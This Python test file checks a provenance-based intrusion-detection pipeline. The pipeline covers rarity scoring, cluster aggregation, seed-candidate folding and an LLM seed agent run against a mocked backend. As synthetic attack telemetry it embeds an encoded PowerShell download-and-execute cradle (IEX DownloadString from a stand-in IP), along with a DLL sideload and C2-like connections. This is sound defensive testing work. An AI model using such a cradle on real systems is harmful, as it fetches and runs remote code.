"""C3-2 单元测试：语义先验稀有度、二阶簇聚合、簇折叠与动态分池、Seed 活跃图控制及提示词版本。

所有场景均为与 A1-A3 完全隔离的盲测合成拓扑，验证跨 OS、跨阶段、零硬编码泛化能力。
"""

from __future__ import annotations

import base64
import json
from pathlib import Path
from typing import Any

from submission_agent.provenance.agents.audit import load_audit_prompt
from submission_agent.provenance.agents.model_client import MockModelBackend, ModelClient
from submission_agent.provenance.agents.seed import SeedAgent, SeedRunSummary, load_seed_prompt
from submission_agent.provenance.agents.trace import load_trace_prompt
from submission_agent.provenance.budget import BudgetManager
from submission_agent.provenance.config import AppConfig, DetectionConfig, SeedConfig
from submission_agent.provenance.detection.engine import run_rule_detection
from submission_agent.provenance.detection.features import compute_edge_features
from submission_agent.provenance.detection.ranking import (
    SeedCandidate,
    get_seed_candidates,
    rank_seed_candidates,
)
from submission_agent.provenance.storage.db import (
    create_secondary_indexes,
    init_schema,
    open_writer_connection,
    verify_and_finalize_db,
)
from submission_agent.provenance.storage.repository import ProvenanceRepository
from submission_agent.provenance.storage.run_store import RunStore


def _ps_b64(script: str) -> str:
    return base64.b64encode(script.encode("utf-16le")).decode("ascii")


class _BlindC32DB:
    def __init__(self, db_path: Path, scenario_id: str = "BLIND-C32-UNIT") -> None:
        self.db_path = db_path
        self.conn = open_writer_connection(db_path)
        init_schema(self.conn, enable_fts5=False)
        self.conn.executemany(
            "INSERT INTO meta(key, value) VALUES (?, ?);",
            [
                ("scenario_id", scenario_id),
                ("build_id", f"build-{scenario_id.lower()}"),
                ("fts5_enabled", "false"),
            ],
        )
        self._eid = 1
        self._edge_id = 1
        self._rec = 1

    def add_entity(
        self,
        etype: str,
        key: str,
        display_name: str,
        *,
        host_id: int | None = None,
        attrs: dict[str, Any] | None = None,
    ) -> int:
        eid = self._eid
        self._eid += 1
        self.conn.execute(
            "INSERT INTO entities(entity_id, type, canonical_key, display_name, host_id, attrs_json) "
            "VALUES (?, ?, ?, ?, ?, ?);",
            (eid, etype, key, display_name, host_id, json.dumps(attrs or {})),
        )
        return eid

    def add_process_instance(self, entity_id: int, host_id: int, pid: int, parent_id: int | None = None) -> None:
        self.conn.execute(
            "INSERT INTO process_instances(entity_id, host_id, pid, parent_id, image_key, status) "
            "VALUES (?, ?, ?, ?, '', 'RESOLVED');",
            (entity_id, host_id, pid, parent_id),
        )

    def add_edge(
        self,
        relation: str,
        subject_id: int,
        object_id: int,
        *,
        host_id: int | None = None,
        user_id: int | None = None,
        session_id: int | None = None,
        flow_id: int | None = None,
        start_us: int = 1_000_000_000,
        outcome: str = "success",
        attrs: dict[str, Any] | None = None,
    ) -> int:
        edge_id = self._edge_id
        self._edge_id += 1
        pid = f"pr-c32u-{edge_id:05d}"
        rec_idx = self._rec
        self._rec += 1
        self.conn.execute(
            "INSERT INTO raw_evidence(physical_id, filepath, record_index, source, observed_us, raw_text, raw_hash, parse_status) "
            "VALUES (?, 'data/blind/ecar.json', ?, 'ECAR', ?, '{}', 'h', 'OK');",
            (pid, rec_idx, start_us),
        )
        self.conn.execute(
            "INSERT INTO edges(edge_id, relation, subject_id, object_id, start_us, host_id, user_id, session_id, flow_id, outcome, resolution_status, attrs_json) "
            "VALUES (?, ?, ?, ?, ?, ?, ?, ?, ?, ?, 'RESOLVED', ?);",
            (
                edge_id,
                relation,
                subject_id,
                object_id,
                start_us,
                host_id,
                user_id,
                session_id,
                flow_id,
                outcome,
                json.dumps(attrs or {}),
            ),
        )
        self.conn.execute(
            "INSERT INTO edge_evidence(edge_id, physical_id, role, match_strength) "
            "VALUES (?, ?, 'DIRECT', 'EXACT');",
            (edge_id, pid),
        )
        return edge_id

    def add_edge_link(self, from_edge_id: int, to_edge_id: int, link_type: str = "SAME_FLOW") -> None:
        self.conn.execute(
            "INSERT INTO edge_links(from_edge_id, to_edge_id, link_type, strength, basis_json) "
            "VALUES (?, ?, ?, 'STRONG', '{}');",
            (from_edge_id, to_edge_id, link_type),
        )

    def finalize(self) -> Path:
        create_secondary_indexes(self.conn)
        ok, errs = verify_and_finalize_db(self.conn)
        assert ok, f"db verify failed: {errs}"
        self.conn.close()
        return self.db_path


def test_semantic_prior_boost_and_benign_longtail_demotion(tmp_path: Path) -> None:
    """验证语义先验压制良性长尾（签名系统 DLL / 只读解码 PS / Tranco 常见域）并抬升恶意高风险长尾。"""
    db = _BlindC32DB(tmp_path / "provenance.sqlite", scenario_id="BLIND-C32-SEM")
    h1 = db.add_entity("HOST", "host:ws-fin-09.acme", "ws-fin-09.acme")

    # 1. LOAD_MODULE 基线 + 签名系统目录罕见 DLL vs 未签名用户下载目录罕见 DLL
    p_app = db.add_entity("PROCESS", "proc:app", "C:\\Program Files\\Acme\\app.exe", host_id=h1)
    f_common_dll = db.add_entity("FILE", "file:ntdll", "C:\\Windows\\System32\\ntdll.dll", host_id=h1)
    for i in range(30):
        db.add_edge(
            "LOAD_MODULE",
            p_app,
            f_common_dll,
            host_id=h1,
            start_us=1_000_000_000 + i * 1000,
            attrs={"signed": "true", "signature_status": "Valid"},
        )

    f_rare_sys = db.add_entity("FILE", "file:rare_sys", "C:\\Windows\\System32\\rare_signed_helper.dll", host_id=h1)
    rare_signed_sys_eid = db.add_edge(
        "LOAD_MODULE",
        p_app,
        f_rare_sys,
        host_id=h1,
        start_us=1_050_000_000,
        attrs={"signed": "true", "signature_status": "Valid"},
    )

    p_drop = db.add_entity("PROCESS", "proc:drop", "C:\\Users\\alice\\Downloads\\pkg\\viewer.exe", host_id=h1)
    f_rare_dl = db.add_entity("FILE", "file:rare_dl", "C:\\Users\\alice\\Downloads\\pkg\\version.dll", host_id=h1)
    rare_unsigned_dl_eid = db.add_edge(
        "LOAD_MODULE",
        p_drop,
        f_rare_dl,
        host_id=h1,
        start_us=1_060_000_000,
        attrs={"signed": "false", "signature_status": "Unsigned"},
    )

    # 2. SPAWN 基线 + 只读解码 PowerShell vs 恶意解码 PowerShell
    p_svc = db.add_entity("PROCESS", "proc:svc", "C:\\Program Files\\Acme\\ops_agent.exe", host_id=h1)
    p_worker = db.add_entity("PROCESS", "proc:worker", "C:\\Program Files\\Acme\\worker.exe", host_id=h1)
    for i in range(30):
        db.add_edge(
            "SPAWN",
            p_svc,
            p_worker,
            host_id=h1,
            start_us=2_000_000_000 + i * 1000,
            attrs={"command_line": "C:\\Program Files\\Acme\\worker.exe --poll"},
        )

    p_ps_benign = db.add_entity("PROCESS", "proc:ps_b", "C:\\Windows\\System32\\WindowsPowerShell\\v1.0\\powershell.exe", host_id=h1)
    rare_benign_ps_eid = db.add_edge(
        "SPAWN",
        p_svc,
        p_ps_benign,
        host_id=h1,
        start_us=2_050_000_000,
        attrs={
            "command_line": "powershell.exe -NoProfile -EncodedCommand "
            + _ps_b64("Get-HotFix | Select-Object HotFixID, InstalledOn")
        },
    )

    p_ps_mal = db.add_entity("PROCESS", "proc:ps_m", "C:\\Windows\\System32\\WindowsPowerShell\\v1.0\\powershell.exe", host_id=h1)
    rare_mal_ps_eid = db.add_edge(
        "SPAWN",
        p_drop,
        p_ps_mal,
        host_id=h1,
        start_us=2_060_000_000,
        attrs={
            "command_line": "powershell.exe -ep bypass -enc "
            + _ps_b64("IEX (New-Object Net.WebClient).DownloadString('http://198.51.100.77/s.ps1')")
        },
    )

    # 3. DNS_QUERY 基线 + Tranco Top-100K 常见域名 vs 罕见未知域名
    d_base = db.add_entity("DOMAIN", "dom:int", "cdn.internal.local")
    for i in range(30):
        db.add_edge("DNS_QUERY", p_app, d_base, host_id=h1, start_us=3_000_000_000 + i * 1000, attrs={"query": "cdn.internal.local"})

    d_tranco = db.add_entity("DOMAIN", "dom:ms", "microsoft.com")
    rare_tranco_eid = db.add_edge(
        "DNS_QUERY", p_app, d_tranco, host_id=h1, start_us=3_050_000_000, attrs={"query": "microsoft.com"}
    )

    d_unknown = db.add_entity("DOMAIN", "dom:unk", "x9k2-telemetry-drop.invalid")
    rare_unknown_eid = db.add_edge(
        "DNS_QUERY", p_drop, d_unknown, host_id=h1, start_us=3_060_000_000, attrs={"query": "x9k2-telemetry-drop.invalid"}
    )

    db_path = db.finalize()
    run_rule_detection(db_path, feature_version="v3", persist=True)
    compute_edge_features(db_path, feature_version="v3", persist=True, top_k_per_relation=5)

    with ProvenanceRepository(db_path) as repo:
        f_sys = repo.get_edge_features(feature_version="v3", edge_id=rare_signed_sys_eid)["items"][0]
        f_dl = repo.get_edge_features(feature_version="v3", edge_id=rare_unsigned_dl_eid)["items"][0]
        assert f_dl["rarity_score"] > f_sys["rarity_score"] + 15.0
        assert f_sys["features"]["semantic_prior_mult"] < 1.0
        assert f_dl["features"]["semantic_prior_boost"] > 0.0

        f_ps_b = repo.get_edge_features(feature_version="v3", edge_id=rare_benign_ps_eid)["items"][0]
        f_ps_m = repo.get_edge_features(feature_version="v3", edge_id=rare_mal_ps_eid)["items"][0]
        assert f_ps_m["rarity_score"] > f_ps_b["rarity_score"] + 20.0
        assert f_ps_b["features"]["semantic_prior_mult"] < 1.0
        assert "benign_readonly_encoded_ps" in f_ps_b["features"]["semantic_prior_reasons"]

        f_dns_t = repo.get_edge_features(feature_version="v3", edge_id=rare_tranco_eid)["items"][0]
        f_dns_u = repo.get_edge_features(feature_version="v3", edge_id=rare_unknown_eid)["items"][0]
        assert f_dns_u["rarity_score"] > f_dns_t["rarity_score"]
        assert "benign_top_domain" in f_dns_t["features"]["semantic_prior_reasons"]


def test_cluster_score_zero_rule_stealth_session_and_ambient_guard(tmp_path: Path) -> None:
    """验证零规则隐蔽同会话多步行为簇可凭 cluster_score 跃升至 Top-12，同时大型背景会话不被错误抬升。"""
    db = _BlindC32DB(tmp_path / "provenance.sqlite", scenario_id="BLIND-C32-STEALTH")
    h1 = db.add_entity("HOST", "host:edge-app-04.prod", "edge-app-04.prod")
    sess_ambient = db.add_entity("SESSION", "sess:ambient", "sess:ambient", host_id=h1)
    sess_stealth = db.add_entity("SESSION", "sess:stealth", "sess:stealth", host_id=h1)

    # 1. 大型常规长生命周期背景会话（420 条零规则边），不得产生 session cluster 抬升
    p_daemon = db.add_entity("PROCESS", "proc:daemon", "/usr/sbin/metricsd", host_id=h1)
    ambient_eids: list[int] = []
    for i in range(420):
        f_tmp = db.add_entity("FILE", f"file:amb:{i}", f"/var/spool/metrics/sample_{i}.dat", host_id=h1)
        eid = db.add_edge(
            "WRITE_FILE",
            p_daemon,
            f_tmp,
            host_id=h1,
            session_id=sess_ambient,
            start_us=1_000_000_000 + i * 5_000_000,
        )
        ambient_eids.append(eid)

    # 2. 40 条互不关联的孤立单次罕见进程（各无共享会话、无规则命中）
    p_cron = db.add_entity("PROCESS", "proc:cron", "/usr/sbin/cron", host_id=h1)
    isolated_eids: list[int] = []
    for i in range(40):
        p_iso = db.add_entity("PROCESS", f"proc:iso:{i}", f"/usr/local/bin/job_{i}", host_id=h1)
        eid = db.add_edge(
            "SPAWN",
            p_cron,
            p_iso,
            host_id=h1,
            start_us=4_000_000_000 + i * 60_000_000,
            attrs={"command_line": f"/usr/local/bin/job_{i} --check"},
        )
        isolated_eids.append(eid)

    # 3. 隐蔽零规则攻击会话：同一 session_id 下出现 4 条不同关系/签名的定制低噪操作（完全不命中静态规则）
    p_sh = db.add_entity("PROCESS", "proc:sh_s", "/bin/dash", host_id=h1)
    p_enum = db.add_entity("PROCESS", "proc:enum", "/opt/custom/inv_probe", host_id=h1)
    p_sync = db.add_entity("PROCESS", "proc:sync", "/opt/custom/inv_sync", host_id=h1)
    f_blob = db.add_entity("FILE", "file:blob", "/var/tmp/.state_cache.bin", host_id=h1)
    flow_out = db.add_entity("FLOW", "flow:stealth", "flow:stealth")
    db.add_process_instance(p_sh, h1, 4100, None)
    db.add_process_instance(p_enum, h1, 4101, p_sh)
    db.add_process_instance(p_sync, h1, 4102, p_sh)

    stealth_e1 = db.add_edge(
        "SPAWN",
        p_sh,
        p_enum,
        host_id=h1,
        session_id=sess_stealth,
        start_us=8_000_000_000,
        attrs={"command_line": "/opt/custom/inv_probe --mode=fast"},
    )
    stealth_e2 = db.add_edge(
        "CREATE_FILE",
        p_enum,
        f_blob,
        host_id=h1,
        session_id=sess_stealth,
        start_us=8_005_000_000,
    )
    stealth_e3 = db.add_edge(
        "SPAWN",
        p_sh,
        p_sync,
        host_id=h1,
        session_id=sess_stealth,
        start_us=8_010_000_000,
        attrs={"command_line": "/opt/custom/inv_sync --in=/var/tmp/.state_cache.bin"},
    )
    stealth_e4 = db.add_edge(
        "CONNECT",
        p_sync,
        flow_out,
        host_id=h1,
        session_id=sess_stealth,
        start_us=8_015_000_000,
        attrs={"dst_ip": "198.51.100.88", "dst_port": 443, "direction": "outbound"},
    )
    stealth_set = {stealth_e1, stealth_e2, stealth_e3, stealth_e4}

    db_path = db.finalize()
    hits, _ = run_rule_detection(db_path, feature_version="v3", persist=True)
    # 确认隐蔽攻击会话本身为零静态规则命中（纯靠二阶簇聚合与语义先验抬升）
    stealth_rule_eids = {h.anchor_edge_id for h in hits} & stealth_set
    assert not stealth_rule_eids, f"unexpected static rule hits on zero-rule stealth session: {stealth_rule_eids}"

    compute_edge_features(db_path, feature_version="v3", persist=True, top_k_per_relation=5)

    with ProvenanceRepository(db_path) as repo:
        f_amb = repo.get_edge_features(feature_version="v3", edge_id=ambient_eids[0])["items"][0]
        assert f_amb["features"]["cluster_key"] != f"sess:{sess_ambient}"

        stealth_scores = [
            repo.get_edge_features(feature_version="v3", edge_id=eid)["items"][0]["features"]["cluster_score"]
            for eid in stealth_set
        ]
        assert max(stealth_scores) >= 45.0

    merged, _, _ = rank_seed_candidates(db_path, feature_version="v3", detection_config=DetectionConfig(feature_version="v3"))
    top12_ids = {c.edge_id for c in merged[:12]}
    assert top12_ids & stealth_set, "zero-rule stealth session anchor must surface into Top-12"
    stealth_anchor = next(c for c in merged[:12] if c.edge_id in stealth_set)
    assert stealth_anchor.cluster_score >= 45.0
    assert len(stealth_anchor.cluster_members) >= 1


def test_cross_layer_flow_cluster_and_folding_preserves_coverage(tmp_path: Path) -> None:
    """验证跨层流簇聚合、同流/同簇折叠节省槽位、兄弟摘要附带及唯一主机/唯一关系零漏网。"""
    db = _BlindC32DB(tmp_path / "provenance.sqlite", scenario_id="BLIND-C32-FLOW")
    h1 = db.add_entity("HOST", "host:wk-dev-22.lan", "wk-dev-22.lan")
    h2 = db.add_entity("HOST", "host:nas-02.lan", "nas-02.lan")

    p_browser = db.add_entity("PROCESS", "proc:br", "C:\\Program Files\\Browser\\browser.exe", host_id=h1)
    for i in range(25):
        fl = db.add_entity("FLOW", f"flow:ben:{i}", f"flow:ben:{i}")
        db.add_edge(
            "CONNECT_ATTEMPT",
            p_browser,
            fl,
            host_id=h1,
            flow_id=fl,
            start_us=1_000_000_000 + i * 1000,
            attrs={"dst_ip": "10.0.0.5", "dst_port": 443, "direction": "outbound"},
        )
        db.add_edge(
            "TLS_HANDSHAKE",
            fl,
            fl,
            host_id=h1,
            flow_id=fl,
            start_us=1_000_000_500 + i * 1000,
            attrs={"server_name": "portal.internal.local"},
        )
        db.add_edge(
            "CERT_OBSERVED",
            fl,
            fl,
            host_id=h1,
            flow_id=fl,
            start_us=1_000_000_800 + i * 1000,
            attrs={"subject": "CN=portal.internal.local", "issuer": "CN=Corp CA"},
        )

    # 跨层异常 C2 流（3 条边共享同一 flow_id=fl_c2）
    p_tmp = db.add_entity("PROCESS", "proc:tmp_upd", "C:\\Users\\bob\\AppData\\Local\\Temp\\upd_agent.exe", host_id=h1)
    fl_c2 = db.add_entity("FLOW", "flow:c2", "flow:c2")
    e_conn = db.add_edge(
        "CONNECT_ATTEMPT",
        p_tmp,
        fl_c2,
        host_id=h1,
        flow_id=fl_c2,
        start_us=5_000_000_000,
        attrs={"dst_ip": "203.0.113.55", "dst_port": 443, "direction": "outbound"},
    )
    e_tls = db.add_edge(
        "TLS_HANDSHAKE",
        fl_c2,
        fl_c2,
        host_id=h1,
        flow_id=fl_c2,
        start_us=5_000_001_000,
        attrs={"server_name": "", "dst_ip": "203.0.113.55", "dst_port": 443},
    )
    e_cert = db.add_edge(
        "CERT_OBSERVED",
        fl_c2,
        fl_c2,
        host_id=h1,
        flow_id=fl_c2,
        start_us=5_000_002_000,
        attrs={"subject": "CN=localhost", "issuer": "CN=localhost"},
    )
    db.add_edge_link(e_conn, e_tls, "SAME_FLOW")
    db.add_edge_link(e_tls, e_cert, "SAME_FLOW")
    c2_flow_set = {e_conn, e_tls, e_cert}

    # 另一台未知主机上的唯一关系边（保底覆盖不得被折叠）
    ent_nas = db.add_entity("EVENT", "ev:nas", "NAS_AUDIT_ALERT", host_id=h2)
    e_nas = db.add_edge("OBSERVED_EVENT", ent_nas, ent_nas, host_id=h2, start_us=6_000_000_000)

    db_path = db.finalize()
    run_rule_detection(db_path, feature_version="v3", persist=True)
    compute_edge_features(db_path, feature_version="v3", persist=True, top_k_per_relation=5)

    with ProvenanceRepository(db_path) as repo:
        f_conn = repo.get_edge_features(feature_version="v3", edge_id=e_conn)["items"][0]
        assert f_conn["features"]["cluster_score"] >= 40.0

    cfg = DetectionConfig(feature_version="v3")
    merged, _, report = rank_seed_candidates(db_path, feature_version="v3", detection_config=cfg)

    # 同流 3 条边折叠为 1 个顶层槽位，且其余 2 条作为 cluster_members 附着在锚点上
    c2_top_level = [c for c in merged if c.edge_id in c2_flow_set]
    assert len(c2_top_level) == 1
    anchor = c2_top_level[0]
    member_ids = {int(m["edge_id"]) for m in anchor.cluster_members}
    assert (c2_flow_set - {anchor.edge_id}).issubset(member_ids)

    # 唯一主机与唯一关系覆盖保持 100%
    assert report.covered_hosts == 2
    assert e_nas in {c.edge_id for c in merged[:12]}

    # 分页完全确定且与 merged 逐项一致
    paged: list[int] = []
    cur: str | None = None
    while True:
        page = get_seed_candidates(db_path, pool="ALL", cursor=cur, limit=5, feature_version="v3", detection_config=cfg)
        paged.extend(it["edge_id"] for it in page["items"])
        cur = page["next_cursor"]
        if not page["truncated"]:
            break
    assert paged == [c.edge_id for c in merged]


def test_seed_agent_max_active_graphs_cap_and_cluster_member_support_ids(tmp_path: Path) -> None:
    """验证 SeedAgent 活跃子图上限抑制 UNCERTAIN 膨胀、保护 HIGH SUSPICIOUS 且放行 cluster_members 引用。"""
    db = _BlindC32DB(tmp_path / "provenance.sqlite", scenario_id="BLIND-C32-CAP")
    h1 = db.add_entity("HOST", "host:cap-node-1", "cap-node-1")
    p1 = db.add_entity("PROCESS", "proc:1", "/bin/sh", host_id=h1)
    eids: list[int] = []
    for i in range(11):
        f = db.add_entity("FILE", f"file:{i}", f"/tmp/item_{i}", host_id=h1)
        eids.append(db.add_edge("CREATE_FILE", p1, f, host_id=h1, start_us=1_000_000_000 + i * 1000))
    db_path = db.finalize()

    folded_member_eid = eids[10]
    candidates: list[SeedCandidate] = []
    for idx, eid in enumerate(eids[:10]):
        candidates.append(
            SeedCandidate(
                edge_id=eid,
                relation="CREATE_FILE",
                subject_id=p1,
                subject_name="/bin/sh",
                object_id=p1,
                object_name=f"/tmp/item_{idx}",
                host_id=h1,
                host_name="cap-node-1",
                user_id=None,
                start_us=1_000_000_000 + idx * 1000,
                outcome="success",
                rank_score=70.0 if idx in (0, 9) else 30.0,
                rule_score=70.0 if idx in (0, 9) else 0.0,
                rarity_score=60.0,
                context_score=40.0,
                pools=["FILE_CONFIG"],
                pool_reasons=[],
                rule_ids=[],
                max_rule_severity=70 if idx in (0, 9) else 0,
                signature=f"sig:{idx}",
                group_id=None,
                group_occurrence_count=1,
                evidence_count=1,
                key_attrs={},
                cluster_score=60.0 if idx == 0 else 0.0,
                cluster_key="proc:1" if idx == 0 else None,
                cluster_members=(
                    [
                        {
                            "edge_id": folded_member_eid,
                            "relation": "CREATE_FILE",
                            "subject": "/bin/sh",
                            "object": "/tmp/item_10",
                            "rank_score": 55.0,
                            "rule_ids": [],
                            "attrs": {},
                        }
                    ]
                    if idx == 0
                    else []
                ),
            )
        )

    calls = {"n": 0}

    def handler(messages: list[dict[str, str]], max_tokens: int, effort: str) -> dict[str, Any]:
        calls["n"] += 1
        payload = json.loads(messages[-1]["content"])
        # 验证 cluster_members 已展示给模型，且其 edge_id 已放行进入 allowed_edge_ids
        assert folded_member_eid in payload["allowed_edge_ids"]
        assert payload["candidates"][0]["cluster_members"][0]["edge_id"] == folded_member_eid

        decs = []
        for idx, c in enumerate(candidates):
            if idx == 0:
                decs.append(
                    {
                        "edge_id": c.edge_id,
                        "verdict": "SUSPICIOUS",
                        "confidence": "HIGH",
                        "reason": "主边与折叠兄弟边构成异常写入簇",
                        "support_edge_ids": [folded_member_eid],
                        "hypothesis": "恶意载荷投放",
                        "questions": ["来源进程是什么？"],
                        "context_queries": [],
                    }
                )
            elif idx == 9:
                decs.append(
                    {
                        "edge_id": c.edge_id,
                        "verdict": "SUSPICIOUS",
                        "confidence": "HIGH",
                        "reason": "批次末尾高置信度攻击种子",
                        "support_edge_ids": [],
                        "hypothesis": "二阶段载荷",
                        "questions": ["后续行为？"],
                        "context_queries": [],
                    }
                )
            elif idx in (1, 2):
                decs.append(
                    {
                        "edge_id": c.edge_id,
                        "verdict": "BENIGN",
                        "confidence": "HIGH",
                        "reason": "常规文件",
                        "support_edge_ids": [],
                        "hypothesis": None,
                        "questions": [],
                        "context_queries": [],
                    }
                )
            else:
                decs.append(
                    {
                        "edge_id": c.edge_id,
                        "verdict": "UNCERTAIN",
                        "confidence": "LOW",
                        "reason": "低置信度待查",
                        "support_edge_ids": [],
                        "hypothesis": "可能正常也可能异常",
                        "questions": ["进一步核查"],
                        "context_queries": [],
                    }
                )
        return {"decisions": decs}

    cfg = AppConfig(seed=SeedConfig(batch_size=10, max_context_rounds=1, max_active_graphs=3))
    budget = BudgetManager(cfg.budget, cfg.model)
    client = ModelClient.from_env(cfg.model, budget, mock_backend=MockModelBackend(handler))

    run_db = tmp_path / "run.sqlite"
    with ProvenanceRepository(db_path) as repo, RunStore(run_db) as store:
        store.init_run(
            run_id="r-cap",
            scenario_id="BLIND-C32-CAP",
            build_id="b1",
            feature_version="v3",
            config_hash=cfg.config_hash(),
        )
        agent = SeedAgent(
            model_client=client,
            repo=repo,
            run_store=store,
            config=cfg,
            run_id="r-cap",
            scenario_id="BLIND-C32-CAP",
        )
        summary = SeedRunSummary(
            scenario_id="BLIND-C32-CAP",
            run_id="r-cap",
            build_id="b1",
            model=cfg.model.name,
            prompt_version=agent.prompt_version,
        )
        decs, stop_err = agent.evaluate_batch(candidates, batch_index=0, summary=summary)
        assert stop_err is None
        assert len(decs) == 10
        assert calls["n"] == 1  # folded_member_eid 一次通过校验，未触发修复调用

        # 2 个 HIGH SUSPICIOUS 必然建图；6 个 LOW UNCERTAIN 受 max_active_graphs=3（半阈值=1 后要求非 LOW 或 rank>=45）拦截
        graphs = store.list_graphs("r-cap", statuses=["ACTIVE"])
        assert len(graphs) <= 3
        seed_eids_in_graphs = {int(g["seed_edge_id"]) for g in graphs}
        assert eids[0] in seed_eids_in_graphs
        assert eids[9] in seed_eids_in_graphs
        # 全部 10 条种子决策仍持久化（不丢失）
        assert len(store.list_seeds("r-cap")) == 10


def test_prompt_versions_and_role_boundaries_loaded() -> None:
    """验证 C3-2 提示词版本升级与核心角色边界条款已生效。"""
    seed_txt, seed_ver = load_seed_prompt()
    trace_txt, trace_ver = load_trace_prompt()
    audit_txt, audit_ver = load_audit_prompt()

    assert seed_ver == "seed-v5"
    assert "decoded_is_benign_readonly" in seed_txt
    assert "cluster_members" in seed_txt

    assert trace_ver == "trace-v7"
    assert "ACCEPT_ATTACK" in trace_txt
    assert "decoded_is_benign_readonly" in trace_txt

    assert audit_ver == "audit-v8"
    assert "PROMOTE_TO_ATTACK" in audit_txt
    assert "decoded_is_benign_readonly" in audit_txt
